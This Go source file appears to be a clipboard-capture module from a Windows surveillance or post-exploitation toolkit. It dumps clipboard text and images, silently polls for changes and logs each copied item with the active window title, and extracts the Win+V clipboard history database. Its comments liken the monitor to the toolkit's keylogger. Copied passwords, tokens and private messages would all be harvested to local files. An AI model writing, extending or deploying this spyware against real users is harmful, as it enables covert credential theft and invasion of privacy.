package main

import (
	"database/sql"
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"image"
	"image/color"
	"image/png"
	"os"
	"os/signal"
	"path/filepath"
	"strings"
	"sync"
	"syscall"
	"time"
	"unsafe"

	_ "modernc.org/sqlite"
)

var (
	modUser32Clipboard   = syscall.NewLazyDLL("user32.dll")
	modKernel32Clipboard = syscall.NewLazyDLL("kernel32.dll")

	procOpenClipboard              = modUser32Clipboard.NewProc("OpenClipboard")
	procCloseClipboard             = modUser32Clipboard.NewProc("CloseClipboard")
	procGetClipboardData           = modUser32Clipboard.NewProc("GetClipboardData")
	procEnumClipboardFormats       = modUser32Clipboard.NewProc("EnumClipboardFormats")
	procGetClipboardSequenceNumber = modUser32Clipboard.NewProc("GetClipboardSequenceNumber")
	procGlobalLock                 = modKernel32Clipboard.NewProc("GlobalLock")
	procGlobalUnlock               = modKernel32Clipboard.NewProc("GlobalUnlock")
	procGlobalSize                 = modKernel32Clipboard.NewProc("GlobalSize")
)

const (
	CF_TEXT        = 1
	CF_BITMAP      = 2
	CF_DIB         = 8
	CF_UNICODETEXT = 13
	CF_HDROP       = 15
	CF_LOCALE      = 16
	CF_DIBV5       = 17
)

// Max display length for clipboard text (beyond this → save to file)
const maxTextDisplay = 2000

// Clipboard monitor global state (mirrors keylogger pattern)
var (
	cmMutex      sync.Mutex
	cmBuffer     []ClipboardEntry
	cmRunning    bool
	cmLiveOutput bool
	cmOutputFile string
	cmLastSeq    uint32
)

// ClipboardEntry represents one clipboard snapshot
type ClipboardEntry struct {
	Timestamp time.Time `json:"ts"`
	Content   string    `json:"content,omitempty"`
	Window    string    `json:"window,omitempty"`
	Type      string    `json:"type"` // "text" or "image"
	ImagePath string    `json:"image_path,omitempty"`
}

// ---- Dispatch ----

func runClipboard(args []string) {
	if len(args) > 0 {
		switch args[0] {
		case "monitor":
			runClipboardMonitor(args[1:])
			return
		case "history":
			runClipboardHistory()
			return
		}
	}
	printClipboard()
}

// ---- Snapshot (one-shot) ----

func printClipboard() {
	fmt.Println("=== Clipboard Contents =================")
	printClipboardText()
	fmt.Println()
	saveClipboardImage()
	fmt.Println()
	printClipboardFormats()
}

func printClipboardText() {
	fmt.Println("--- Clipboard Text ---")

	text, err := readClipboardText()
	if err != nil {
		fmt.Printf("  [err] %v\n", err)
		return
	}
	if text == "" {
		fmt.Println("  (clipboard contains no text)")
		return
	}

	if len(text) > maxTextDisplay {
		path, err := saveTextToFile(text)
		if err != nil {
			fmt.Printf("  [err] save failed: %v\n", err)
			return
		}
		fmt.Printf("  Text too long (%d bytes), saved to: %s\n", len(text), path)
	} else {
		fmt.Printf("  %s\n", text)
	}
}

func printClipboardFormats() {
	fmt.Println("--- Clipboard Formats ---")

	formats := enumClipboardFormats()
	if len(formats) == 0 {
		fmt.Println("  (no formats available)")
		return
	}

	formatNames := map[uint32]string{
		1:     "CF_TEXT",
		2:     "CF_BITMAP",
		3:     "CF_METAFILEPICT",
		4:     "CF_SYLK",
		5:     "CF_DIF",
		6:     "CF_TIFF",
		7:     "CF_OEMTEXT",
		8:     "CF_DIB",
		9:     "CF_PALETTE",
		10:    "CF_PENDATA",
		11:    "CF_RIFF",
		12:    "CF_WAVE",
		13:    "CF_UNICODETEXT",
		14:    "CF_ENHMETAFILE",
		15:    "CF_HDROP",
		16:    "CF_LOCALE",
		17:    "CF_DIBV5",
		0xC000: "Private/Registered",
	}

	for _, f := range formats {
		if name, ok := formatNames[f]; ok {
			fmt.Printf("  0x%04X (%s)\n", f, name)
		} else {
			fmt.Printf("  0x%04X\n", f)
		}
	}
}

// ---- Image ----

func saveClipboardImage() (string, error) {
	fmt.Println("--- Clipboard Image ---")

	data, err := readClipboardDIB()
	if err != nil {
		fmt.Printf("  [info] %v\n", err)
		return "", err
	}
	if data == nil {
		fmt.Println("  (clipboard contains no image)")
		return "", nil
	}

	img, err := dibToImage(data)
	if err != nil {
		fmt.Printf("  [err] decode failed: %v\n", err)
		return "", err
	}

	path, err := saveImageAsBase64(img)
	if err != nil {
		fmt.Printf("  [err] save failed: %v\n", err)
		return "", err
	}
	fmt.Printf("  Image saved to: %s\n", path)
	return path, nil
}

func readClipboardDIB() ([]byte, error) {
	ret, _, _ := procOpenClipboard.Call(0)
	if ret == 0 {
		return nil, fmt.Errorf("OpenClipboard failed")
	}
	defer procCloseClipboard.Call()

	// Try CF_DIBV5 first (richer), fall back to CF_DIB
	handle, _, _ := procGetClipboardData.Call(CF_DIBV5)
	if handle == 0 {
		handle, _, _ = procGetClipboardData.Call(CF_DIB)
	}
	if handle == 0 {
		return nil, nil
	}

	lock, _, _ := procGlobalLock.Call(handle)
	if lock == 0 {
		return nil, fmt.Errorf("GlobalLock failed")
	}
	defer procGlobalUnlock.Call(handle)

	size, _, _ := procGlobalSize.Call(handle)
	if size == 0 {
		return nil, nil
	}

	dib := make([]byte, size)
	copy(dib, unsafe.Slice((*byte)(unsafe.Pointer(lock)), size))
	return dib, nil
}

func dibToImage(dib []byte) (image.Image, error) {
	if len(dib) < 4 {
		return nil, fmt.Errorf("DIB too short")
	}

	biSize := int(binary.LittleEndian.Uint32(dib[:4]))
	if biSize < 40 || len(dib) < biSize {
		return nil, fmt.Errorf("invalid DIB header size: %d", biSize)
	}

	// BITMAPINFOHEADER fields
	width := int(int32(binary.LittleEndian.Uint32(dib[4:8])))
	heightRaw := int(int32(binary.LittleEndian.Uint32(dib[8:12])))
	biPlanes := int(binary.LittleEndian.Uint16(dib[12:14]))
	biBitCount := int(binary.LittleEndian.Uint16(dib[14:16]))
	biCompression := int(binary.LittleEndian.Uint32(dib[16:20]))

	if biPlanes != 1 {
		return nil, fmt.Errorf("unsupported planes: %d", biPlanes)
	}

	topDown := heightRaw < 0
	height := heightRaw
	if topDown {
		height = -height
	}

	// Determine pixel data offset (after header + color table)
	pixelOffset := biSize
	if biBitCount <= 8 {
		colorCount := 1 << uint(biBitCount)
		pixelOffset = biSize + colorCount*4
	} else if biBitCount == 16 {
		if biCompression == 3 { // BI_BITFIELDS
			pixelOffset = biSize + 3*4
		}
	}

	if pixelOffset > len(dib) {
		return nil, fmt.Errorf("pixel offset beyond data")
	}
	pixelData := dib[pixelOffset:]

	// Stride: each row aligned to 4 bytes
	bpp := biBitCount
	rowBytes := ((width*bpp + 31) / 32) * 4

	img := image.NewRGBA(image.Rect(0, 0, width, height))

	for y := 0; y < height; y++ {
		srcY := y
		if !topDown {
			srcY = height - 1 - y
		}
		rowStart := srcY * rowBytes
		if rowStart+rowBytes > len(pixelData) {
			continue
		}
		row := pixelData[rowStart : rowStart+rowBytes]

		for x := 0; x < width; x++ {
			r, g, b, a := getPixel(row, x, bpp)
			img.Set(x, y, color.RGBA{R: r, G: g, B: b, A: a})
		}
	}

	return img, nil
}

func getPixel(row []byte, x, bpp int) (uint8, uint8, uint8, uint8) {
	switch bpp {
	case 32:
		off := x * 4
		if off+3 < len(row) {
			return row[off+2], row[off+1], row[off], row[off+3]
		}
		return 0, 0, 0, 255
	case 24:
		off := x * 3
		if off+2 < len(row) {
			return row[off+2], row[off+1], row[off], 255
		}
		return 0, 0, 0, 255
	case 16:
		off := x * 2
		if off+1 < len(row) {
			pix := uint16(row[off]) | uint16(row[off+1])<<8
			r := uint8((pix >> 10) & 0x1F) * 255 / 31
			g := uint8((pix >> 5) & 0x1F) * 255 / 31
			b := uint8(pix & 0x1F) * 255 / 31
			return r, g, b, 255
		}
		return 0, 0, 0, 255
	case 8:
		if x < len(row) {
			v := row[x]
			return v, v, v, 255
		}
		return 0, 0, 0, 255
	default:
		return 0, 0, 0, 255
	}
}

// ---- Save to file ----

func saveTextToFile(text string) (string, error) {
	exe, err := os.Executable()
	if err != nil {
		exe = "."
	}
	dir := filepath.Dir(exe)

	name := fmt.Sprintf("clipboard_text_%s.txt", time.Now().Format("150405.000"))
	path := filepath.Join(dir, name)

	for i := 1; ; i++ {
		if _, err := os.Stat(path); os.IsNotExist(err) {
			break
		}
		name = fmt.Sprintf("clipboard_text_%s_%d.txt", time.Now().Format("150405.000"), i)
		path = filepath.Join(dir, name)
	}

	if err := os.WriteFile(path, []byte(text), 0644); err != nil {
		return "", err
	}
	return path, nil
}

func saveImageAsBase64(img image.Image) (string, error) {
	var pngBuf strings.Builder
	if err := png.Encode(&pngBuf, img); err != nil {
		return "", fmt.Errorf("png encode: %w", err)
	}
	b64 := base64.StdEncoding.EncodeToString([]byte(pngBuf.String()))

	exe, err := os.Executable()
	if err != nil {
		exe = "."
	}
	dir := filepath.Dir(exe)

	name := fmt.Sprintf("clipboard_image_%s.b64", time.Now().Format("150405.000"))
	path := filepath.Join(dir, name)

	for i := 1; ; i++ {
		if _, err := os.Stat(path); os.IsNotExist(err) {
			break
		}
		name = fmt.Sprintf("clipboard_image_%s_%d.b64", time.Now().Format("150405.000"), i)
		path = filepath.Join(dir, name)
	}

	if err := os.WriteFile(path, []byte(b64), 0644); err != nil {
		return "", err
	}
	return path, nil
}

// ========================================================================
// Clipboard Monitor (background watcher, mirrors keylogger pattern)
// ========================================================================

func runClipboardMonitor(args []string) {
	timeout := 15
	cmLiveOutput = false
	cmOutputFile = ""

	for i := 0; i < len(args); i++ {
		switch args[i] {
		case "--timeout", "-t":
			if i+1 < len(args) {
				fmt.Sscanf(args[i+1], "%d", &timeout)
				i++
			}
		case "--output", "-o":
			if i+1 < len(args) {
				cmOutputFile = args[i+1]
				i++
			}
		case "--live", "-l":
			cmLiveOutput = true
		}
	}

	fmt.Printf("--- Clipboard Monitor ---\n")
	fmt.Printf("  Monitoring clipboard changes for %d seconds...\n", timeout)
	if cmOutputFile != "" {
		fmt.Printf("  Output file: %s\n", cmOutputFile)
	}
	if cmLiveOutput {
		fmt.Printf("  Live output: ON\n")
	}
	fmt.Printf("  Press Ctrl+C to stop early.\n\n")

	if err := startClipboardMonitor(); err != nil {
		fmt.Printf("  [err] Failed to start clipboard monitor: %v\n", err)
		return
	}
	defer stopClipboardMonitor()

	sigCh := make(chan os.Signal, 1)
	signal.Notify(sigCh, os.Interrupt, syscall.SIGTERM)

	select {
	case <-sigCh:
		fmt.Println("\n  Interrupted, stopping...")
	case <-time.After(time.Duration(timeout) * time.Second):
		fmt.Println("\n  Timeout reached, stopping...")
	}

	signal.Stop(sigCh)
	stopClipboardMonitor()
	dumpClipboardBuffer()
}

func startClipboardMonitor() error {
	cmMutex.Lock()
	if cmRunning {
		cmMutex.Unlock()
		return nil
	}
	cmBuffer = nil
	cmRunning = true
	cmLastSeq = getClipboardSeq()
	cmMutex.Unlock()

	go func() {
		pollInterval := 300 * time.Millisecond

		for {
			cmMutex.Lock()
			if !cmRunning {
				cmMutex.Unlock()
				return
			}
			cmMutex.Unlock()

			seq := getClipboardSeq()
			cmMutex.Lock()
			if seq != 0 && seq != cmLastSeq {
				cmLastSeq = seq
				cmMutex.Unlock()
				captureClipboard()
			} else {
				cmMutex.Unlock()
			}

			time.Sleep(pollInterval)
		}
	}()

	return nil
}

func stopClipboardMonitor() {
	cmMutex.Lock()
	cmRunning = false
	cmMutex.Unlock()
}

func captureClipboard() {
	text, err := readClipboardText()
	if err != nil || text == "" {
		return
	}

	window := ""
	hwnd, _, _ := procGetForegroundWindow.Call()
	if hwnd != 0 {
		window = getWindowTextDesktop(hwnd)
	}

	cmMutex.Lock()
	entry := ClipboardEntry{
		Timestamp: time.Now(),
		Content:   text,
		Window:    window,
		Type:      "text",
	}
	cmBuffer = append(cmBuffer, entry)
	isLive := cmLiveOutput
	cmMutex.Unlock()

	if isLive {
		fmt.Printf("\n[%s] [%s]\n  %s\n",
			entry.Timestamp.Format("15:04:05.000"),
			entry.Window,
			truncateString(entry.Content, 120))
	}
}

func dumpClipboardBuffer() {
	cmMutex.Lock()
	data := cmBuffer
	cmBuffer = nil
	cmMutex.Unlock()

	if len(data) == 0 {
		fmt.Println("  (no clipboard changes captured)")
		return
	}

	var sb strings.Builder
	sb.WriteString(fmt.Sprintf("\n=== Clipboard Monitor Report ===\n"))
	sb.WriteString(fmt.Sprintf("  Captured %d changes\n\n", len(data)))

	for i, e := range data {
		content := e.Content
		if len(content) > maxTextDisplay {
			content = content[:maxTextDisplay] + fmt.Sprintf("\n  (... %d more bytes)", len(e.Content)-maxTextDisplay)
		}
		sb.WriteString(fmt.Sprintf("--- #%d [%s] Window: %s ---\n%s\n\n",
			i+1, e.Timestamp.Format("15:04:05.000"), e.Window, content))
	}
	sb.WriteString(fmt.Sprintf("=== End (%d changes) ===\n", len(data)))

	output := sb.String()

	if cmOutputFile != "" {
		if err := os.WriteFile(cmOutputFile, []byte(output), 0600); err != nil {
			fmt.Printf("  [err] Failed to write output file: %v\n", err)
			fmt.Print(output)
		} else {
			fmt.Printf("  Clipboard monitor output saved to: %s (%d bytes, %d changes)\n",
				cmOutputFile, len(output), len(data))
		}
	} else {
		fmt.Print(output)
	}
}

// ---- Win32 Helpers ----

func getClipboardSeq() uint32 {
	ret, _, _ := procGetClipboardSequenceNumber.Call()
	return uint32(ret)
}

// ---- Win32 API ----

func readClipboardText() (string, error) {
	ret, _, _ := procOpenClipboard.Call(0)
	if ret == 0 {
		return "", fmt.Errorf("OpenClipboard failed (maybe already open)")
	}
	defer procCloseClipboard.Call()

	// Try CF_UNICODETEXT first
	handle, _, _ := procGetClipboardData.Call(CF_UNICODETEXT)
	if handle == 0 {
		// Fall back to CF_TEXT
		handle, _, _ = procGetClipboardData.Call(CF_TEXT)
	}
	if handle == 0 {
		return "", nil
	}

	lock, _, _ := procGlobalLock.Call(handle)
	if lock == 0 {
		return "", fmt.Errorf("GlobalLock failed")
	}
	defer procGlobalUnlock.Call(handle)

	size, _, _ := procGlobalSize.Call(handle)
	if size == 0 {
		return "", nil
	}

	// Read as UTF-16 first, fall back to ANSI
	data := make([]uint16, size/2)
	copy(data, unsafe.Slice((*uint16)(unsafe.Pointer(lock)), len(data)))
	text := syscall.UTF16ToString(data)

	if text == "" {
		// Try CF_TEXT as ANSI
		buf := make([]byte, size)
		copy(buf, unsafe.Slice((*byte)(unsafe.Pointer(lock)), len(buf)))
		// Find null terminator
		for i, b := range buf {
			if b == 0 {
				buf = buf[:i]
				break
			}
		}
		text = string(buf)
	}

	return text, nil
}

func enumClipboardFormats() []uint32 {
	ret, _, _ := procOpenClipboard.Call(0)
	if ret == 0 {
		return nil
	}
	defer procCloseClipboard.Call()

	var formats []uint32
	var format uint32

	for {
		ret, _, _ := procEnumClipboardFormats.Call(uintptr(format))
		if ret == 0 {
			break
		}
		format = uint32(ret)
		formats = append(formats, format)
	}

	return formats
}

// ========================================================================
// Clipboard History (Win+V feature, Windows 10 1809+)
// ========================================================================

func runClipboardHistory() {
	fmt.Println("=== Clipboard History (Win+V) =================")

	localAppData := os.Getenv("LOCALAPPDATA")
	if localAppData == "" {
		fmt.Println("  [err] Cannot determine LOCALAPPDATA path")
		return
	}

	dbPath := filepath.Join(localAppData, "Microsoft", "Windows", "Clipboard", "ClipboardHistory.db")

	if _, err := os.Stat(dbPath); os.IsNotExist(err) {
		fmt.Println("  Clipboard history database not found.")
		fmt.Println("  Possible reasons:")
		fmt.Println("    - Clipboard history is disabled (Settings > System > Clipboard)")
		fmt.Println("    - Windows version does not support clipboard history (requires 10 1809+)")
		fmt.Printf("    - Expected path: %s\n", dbPath)
		return
	}

	fmt.Printf("  Database: %s\n\n", dbPath)

	// Try to copy the database to temp to avoid locking issues
	tmpPath := copyToTemp(dbPath)
	if tmpPath == "" {
		tmpPath = dbPath
	}
	if tmpPath != dbPath {
		defer os.Remove(tmpPath)
	}

	db, err := openSQLite(tmpPath)
	if err != nil {
		fmt.Printf("  [err] Failed to open database: %v\n", err)
		return
	}
	defer db.Close()

	// Query clipboard history entries
	rows, err := dbQuery(db, "SELECT Id, Timestamp, Type, Data FROM ClipboardHistory ORDER BY Timestamp DESC LIMIT 50")
	if err != nil {
		// Try alternative schema
		rows, err = dbQuery(db, "SELECT rowid, * FROM ClipboardHistory ORDER BY rowid DESC LIMIT 50")
		if err != nil {
			fmt.Printf("  [err] Failed to query database: %v\n", err)
			fmt.Println("  Database schema may be different than expected.")
			return
		}
	}

	if len(rows) == 0 {
		fmt.Println("  (no clipboard history entries found)")
		return
	}

	fmt.Printf("  Found %d clipboard history entries:\n\n", len(rows))

	for i, row := range rows {
		fmt.Printf("--- #%d ---\n", i+1)
		for key, val := range row {
			// Truncate long values
			valStr := fmt.Sprintf("%v", val)
			if len(valStr) > 200 {
				valStr = valStr[:200] + fmt.Sprintf("... (%d bytes)", len(valStr))
			}
			fmt.Printf("  %s: %s\n", key, valStr)
		}
		fmt.Println()
	}
}

// ---- SQLite helpers for clipboard history ----

func openSQLite(path string) (*sql.DB, error) {
	db, err := sql.Open("sqlite", path)
	if err != nil {
		return nil, err
	}
	return db, nil
}

func dbQuery(db *sql.DB, query string) ([]map[string]interface{}, error) {
	rows, err := db.Query(query)
	if err != nil {
		return nil, err
	}
	defer rows.Close()

	cols, err := rows.Columns()
	if err != nil {
		return nil, err
	}

	var results []map[string]interface{}
	for rows.Next() {
		values := make([]interface{}, len(cols))
		valuePtrs := make([]interface{}, len(cols))
		for i := range values {
			valuePtrs[i] = &values[i]
		}

		if err := rows.Scan(valuePtrs...); err != nil {
			continue
		}

		row := make(map[string]interface{})
		for i, col := range cols {
			val := values[i]
			// Convert []byte to string for display
			if b, ok := val.([]byte); ok {
				row[col] = string(b)
			} else {
				row[col] = val
			}
		}
		results = append(results, row)
	}

	return results, nil
}
